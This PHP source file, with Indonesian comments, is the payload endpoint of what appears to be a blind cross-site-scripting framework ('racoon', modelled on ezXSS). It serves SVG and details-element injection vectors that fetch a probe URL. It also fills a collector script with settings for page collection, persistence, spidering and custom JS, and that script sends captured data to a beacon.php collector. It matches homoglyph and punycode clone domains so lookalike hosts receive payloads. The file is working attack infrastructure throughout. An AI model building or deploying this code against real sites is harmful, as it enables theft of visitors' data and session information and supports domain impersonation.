<?php
declare(strict_types=1);
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/lib/store.php';
require_once __DIR__ . '/lib/payload-config.php';
require_once __DIR__ . '/lib/auth.php';
require_once __DIR__ . '/lib/probe-log.php';
require_once __DIR__ . '/lib/shortboost.php';

$slug = preg_replace('/[^a-z0-9_-]/i', '', (string)($_GET['slug'] ?? ''));
if ($slug === '') {
    $slug = 'racoon';
}
// Slug lama tetap diterima sebagai alias transisi.
if ($slug === 'spas1') {
    $slug = 'racoon';
}
$payload = null;
if (array_key_exists('identifier', $_GET)) {
    // Mode identifier ala ezXSS: cocokkan host+path, fallback ke default racoon.
    $identifier = strtolower(trim((string) ($_GET['identifier'] ?? ''), '/'));
    $host = strtolower((string) preg_replace('/:\d+$/', '', (string) ($_SERVER['HTTP_HOST'] ?? '')));
    // Host homoglyph/shortboost (termasuk bentuk punycode-nya) dinormalkan
    // kembali ke identifier ASCII agar pencocokan domain clone tetap kena.
    $hostNorm = shortboost_normalize_host($host);
    $wantPath = $hostNorm . ($identifier !== '' ? '/' . $identifier : '');
    $domainPayload = null;
    foreach (payloads_store()->all() as $p) {
        $ident = shortboost_normalize_host(strtolower(trim((string) ($p['identifier'] ?? ''), '/')));
        if ($ident !== '' && $ident === $wantPath) {
            $payload = $p;
            break;
        }
        if ($ident !== '' && $ident === $hostNorm && !$domainPayload) {
            $domainPayload = $p;
        }
    }
    if (!$payload) {
        $payload = $domainPayload;
    }
    if (!$payload) {
        foreach (payloads_store()->all() as $p) {
            if (($p['slug'] ?? '') === 'racoon') {
                $payload = $p;
                break;
            }
        }
    }
    // Route probe gaya ezXSS: path /*<char> pada domain identifier
    // mencatat probe sesuai direktifnya lalu membalas 204.
    $probeChars = ['i' => 'img-src', 's' => 'style-src', 'm' => 'media-src', 'f' => 'font-src',
        'r' => 'frame-src', 'o' => 'object-src', 'n' => 'manifest-src', 'p' => 'prefetch',
        'c' => 'connect-src', 'v' => 'navigation', 'l' => 'preload', 'k' => 'form-action'];
    if ($payload && preg_match('/^\*([a-z])$/', $identifier, $cm) && isset($probeChars[$cm[1]])) {
        probe_log($payload, array_merge($_GET, ['kind' => 'probe', 'probe' => $probeChars[$cm[1]]]), $_SERVER);
        http_response_code(204);
        exit;
    }
} else {
    foreach (payloads_store()->all() as $p) {
        if (($p['slug'] ?? '') === $slug) {
            $payload = $p;
            break;
        }
    }
}

header('Content-Type: application/javascript; charset=utf-8');
header('Cache-Control: no-store');
header('Access-Control-Allow-Origin: *');

if (!$payload) {
    http_response_code(404);
    echo '// payload tidak ditemukan';
    exit;
}

$kind = substr((string) ($_GET['kind'] ?? ($payload['kind'] ?? 'script')), 0, 40);
$test = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($_GET['test'] ?? ''), 0, 80)) ?: '';
$collector = rtrim((string) (defined('APP_URL') ? APP_URL : ''), '/');
if ($collector === '') {
    $collector = ((!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http') . '://' . ($_SERVER['HTTP_HOST'] ?? '');
}

// Probe GET/HEAD untuk tipe HTML/image/no-JS. Dengan begitu p.php bisa
// melayani <img>, <svg>, <details>, atau request probe tanpa menjalankan
// collector JS, dan tetap mencatat koneksi di reports.json.
$isProbeKind = in_array($kind, ['image', 'svg', 'details', 'html', 'probe'], true);
$reqMethod = (string) ($_SERVER['REQUEST_METHOD'] ?? 'GET');
if ($isProbeKind && (in_array($reqMethod, ['GET', 'HEAD'], true) || ($kind === 'probe' && $reqMethod === 'POST'))) {
    probe_log($payload, $_GET, $_SERVER);

    if ($kind === 'probe') {
        http_response_code(204);
        exit;
    }

    if ($kind === 'html') {
        $html = str_replace(
            ['{{TEST}}', '{{SLUG}}'],
            [$test, (string) $payload['slug']],
            (string) ($payload['payload'] ?? '')
        );
        if (trim($html) === '') {
            $html = '<!doctype html><meta charset="utf-8"><title>racoon⁵</title><p>racoon⁵</p>';
        }
        header('Content-Type: text/html; charset=utf-8');
        if (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'HEAD') {
            http_response_code(200);
            exit;
        }
        echo $html;
        exit;
    }

    $probeUrl = $collector . '/p.php?slug=' . rawurlencode((string) $payload['slug'])
        . '&kind=probe&probe=' . rawurlencode($kind)
        . ($test !== '' ? '&test=' . rawurlencode($test) : '');

    if ($kind === 'image') {
        header('Content-Type: image/gif');
        header('Cache-Control: no-store');
        if (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'HEAD') {
            http_response_code(200);
            exit;
        }
        echo base64_decode('R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==');
        exit;
    }

    if ($kind === 'svg') {
        $js = 'fetch(' . json_encode($probeUrl, JSON_UNESCAPED_SLASHES) . ').catch(function () {});';
        $svg = '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1">'
            . '<script><![CDATA[' . $js . ']]></script></svg>';
        header('Content-Type: image/svg+xml');
        header('Cache-Control: no-store');
        if (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'HEAD') {
            http_response_code(200);
            exit;
        }
        echo $svg;
        exit;
    }

    if ($kind === 'details') {
        $toggle = 'fetch(' . json_encode($probeUrl, JSON_UNESCAPED_SLASHES) . ')';
        $html = '<!doctype html><meta charset="utf-8">'
            . '<details open ontoggle="' . e($toggle) . '"><summary>racoon⁵</summary><p>probe</p></details>'
            . '<script>document.addEventListener("DOMContentLoaded",function(){'
            . 'var d=document.querySelector("details");if(d)d.dispatchEvent(new Event("toggle"));});</script>';
        header('Content-Type: text/html; charset=utf-8');
        header('Cache-Control: no-store');
        if (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'HEAD') {
            http_response_code(200);
            exit;
        }
        echo $html;
        exit;
    }
}

$config = payload_config($payload);
$pid = json_encode((string)$payload['slug']);
$collector = rtrim((string)(defined('APP_URL') ? APP_URL : ''), '/');
if ($collector === '') {
    $collector = ((!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http') . '://' . ($_SERVER['HTTP_HOST'] ?? '');
}
$collectorBuilt = __DIR__ . '/assets/collector-built.js';
$js = is_file($collectorBuilt) ? (string) file_get_contents($collectorBuilt) : '';
if ($js === '') {
    http_response_code(500);
    echo '// racoon collector build missing — run php ops/build-collector.php';
    exit;
}
$js = str_replace('__RAC_BEACON_JSON__', json_encode($collector . '/beacon.php', JSON_UNESCAPED_SLASHES), $js);
$racNc = array_values(array_filter(array_keys($config['collect']), static fn ($k): bool => $k !== 'ip' && empty($config['collect'][$k])));
$js = str_replace('__RAC_CONFIG_JSON__', json_encode([
    'pages' => $config['pages'],
    'collect' => $config['collect'],
    'persistent' => (bool) $config['persistent'],
    'spider' => (bool) $config['spider'],
    'extensions' => $config['extensions'],
    'bb' => $collector,
    'mb' => (int) (MAX_BODY * 0.7),
    'nc' => $racNc,
], JSON_UNESCAPED_UNICODE), $js);
$js = str_replace('__RAC_CUSTOM_JS_JSON__', json_encode($config['customjs'], JSON_UNESCAPED_UNICODE), $js);
$js = str_replace('__RAC_CUSTOM_JS_AFTER_JSON__', json_encode($config['customjs_after'] ?? '', JSON_UNESCAPED_UNICODE), $js);
$js = str_replace('__RAC_TEST_JSON__', json_encode($test), $js);
$js = str_replace('__RAC_PID_JSON__', $pid, $js);
echo $js;
